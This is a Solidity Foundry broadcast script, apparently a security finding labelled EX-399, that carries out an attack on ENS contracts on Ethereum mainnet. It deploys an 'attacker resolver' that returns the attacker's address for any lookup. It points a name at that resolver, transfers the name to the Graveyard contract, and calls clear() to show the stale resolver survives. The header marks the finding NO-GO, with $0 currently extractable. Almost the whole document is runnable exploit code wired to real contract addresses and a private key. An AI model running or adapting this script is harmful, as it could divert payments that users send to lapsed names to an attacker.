// SPDX-License-Identifier: MIT
pragma solidity 0.8.25;

// EX-399 — ENS mainnet immutable Graveyard clear() leaves stale ENSv1 resolver.
// Chain: Ethereum mainnet (chain id 1). VERDICT: NO-GO (no protocol-held funds; victim-dependent
// legacy ENSv1 payment after reservation lapse; realizable extraction now $0).
// Guarded broadcast script. Reads PRIVATE_KEY, NAME_LABEL, ATTACKER_RESOLVER, STEP from env;
// never prints the key. Required env confirmation: CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX399
//
// Steps:
//   setup -> deploy/use AttackerResolver, ENSRegistry.setResolver(node, resolver), setOwner(node, Graveyard)
//   clear -> anyone calls Graveyard.clear([dnsName]) ; deployed Graveyard leaves stale resolver intact

import "forge-std/Script.sol";

interface IENSRegistryC {
    function owner(bytes32 node) external view returns (address);
    function resolver(bytes32 node) external view returns (address);
    function setResolver(bytes32 node, address resolver) external;
    function setOwner(bytes32 node, address owner) external;
}

interface IGraveyardC {
    function clear(bytes[] calldata names) external;
}

interface IBaseRegistrarC {
    function nameExpires(uint256 tokenId) external view returns (uint256);
}

interface IETHRegistryC {
    function getStatus(uint256 anyId) external view returns (uint8);
    function getExpiry(uint256 anyId) external view returns (uint64);
}

contract EnAttackerResolver {
    address public immutable attacker;
    constructor(address attacker_) { attacker = attacker_; }
    function addr(bytes32) external view returns (address) { return attacker; }
    function supportsInterface(bytes4) external pure returns (bool) { return true; }
}

contract Ens is Script {
    address constant ENS = 0x00000000000C2E074eC69A0dFb2997BA6C7d2e1e;
    address constant GRAVEYARD = 0xDa021A2C1C2F99574D861Ef8c6fA745851BEB7F6;
    address constant BASE = 0x57f1887a8BF19b14fC0dF6Fd9B2acc9Af147eA85;
    address constant ETH_REGISTRY = 0xf60aba43E1f7F3DAB1186Ff03B561401C9Df85E2;
    uint256 constant CHAIN_ID = 1;

    function _requireConfirm() internal view {
        require(
            keccak256(bytes(vm.envString("CONFIRM_BROADCAST"))) == keccak256(bytes("YES_I_UNDERSTAND_EX399")),
            "EX399: set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX399"
        );
        require(block.chainid == CHAIN_ID, "EX399: wrong chain id");
    }

    function _ethNode() internal pure returns (bytes32) {
        return keccak256(abi.encodePacked(bytes32(0), keccak256(bytes("eth"))));
    }

    function _nameNode(string memory label) internal pure returns (bytes32) {
        return keccak256(abi.encodePacked(_ethNode(), keccak256(bytes(label))));
    }

    function _dnsName(string memory label) internal pure returns (bytes memory) {
        bytes memory l = bytes(label);
        return abi.encodePacked(uint8(l.length), l, uint8(3), bytes("eth"), uint8(0));
    }

    function run() external {
        _requireConfirm();
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        string memory step = vm.envOr("STEP", string("setup"));
        string memory label = vm.envString("NAME_LABEL");
        require(bytes(label).length > 0 && bytes(label).length <= 255, "EX399: NAME_LABEL required");
        bytes32 node = _nameNode(label);

        if (keccak256(bytes(step)) == keccak256(bytes("setup"))) {
            _setup(pk, attacker, node, label);
        } else if (keccak256(bytes(step)) == keccak256(bytes("clear"))) {
            _clear(pk, node, label);
        } else {
            revert("EX399: STEP must be setup|clear");
        }
    }

    function _setup(uint256 pk, address attacker, bytes32 node, string memory label) internal {
        require(IENSRegistryC(ENS).owner(node) == attacker, "EX399: sender is not ENSv1 node owner");
        address resolverAddr = vm.envOr("ATTACKER_RESOLVER", address(0));
        if (resolverAddr != address(0)) {
            require(resolverAddr.code.length > 0, "EX399: ATTACKER_RESOLVER has no code");
        }
        uint256 expires = IBaseRegistrarC(BASE).nameExpires(uint256(keccak256(bytes(label))));
        uint8 status = IETHRegistryC(ETH_REGISTRY).getStatus(uint256(keccak256(bytes(label))));
        uint64 v2Expiry = IETHRegistryC(ETH_REGISTRY).getExpiry(uint256(keccak256(bytes(label))));

        vm.startBroadcast(pk);
        address resolver = resolverAddr;
        if (resolver == address(0)) {
            EnAttackerResolver ar = new EnAttackerResolver(attacker);
            resolver = address(ar);
        }
        IENSRegistryC(ENS).setResolver(node, resolver);
        IENSRegistryC(ENS).setOwner(node, GRAVEYARD);
        vm.stopBroadcast();

        require(IENSRegistryC(ENS).owner(node) == GRAVEYARD, "EX399: owner not graveyard");
        require(IENSRegistryC(ENS).resolver(node) == resolver, "EX399: resolver not set");
        require(expires > 0 || status == 0, "EX399: unexpected name state");
        if (status != 0) require(v2Expiry > 0, "EX399: missing v2 reservation expiry");
    }

    function _clear(uint256 pk, bytes32 node, string memory label) internal {
        require(IENSRegistryC(ENS).owner(node) == GRAVEYARD, "EX399: node not owned by Graveyard");
        address preResolver = IENSRegistryC(ENS).resolver(node);
        require(preResolver != address(0), "EX399: resolver already zero (nothing to preserve)");
        bytes[] memory names = new bytes[](1);
        names[0] = _dnsName(label);

        vm.startBroadcast(pk);
        IGraveyardC(GRAVEYARD).clear(names);
        vm.stopBroadcast();

        require(IENSRegistryC(ENS).resolver(node) == preResolver, "EX399: resolver unexpectedly cleared");
    }
}
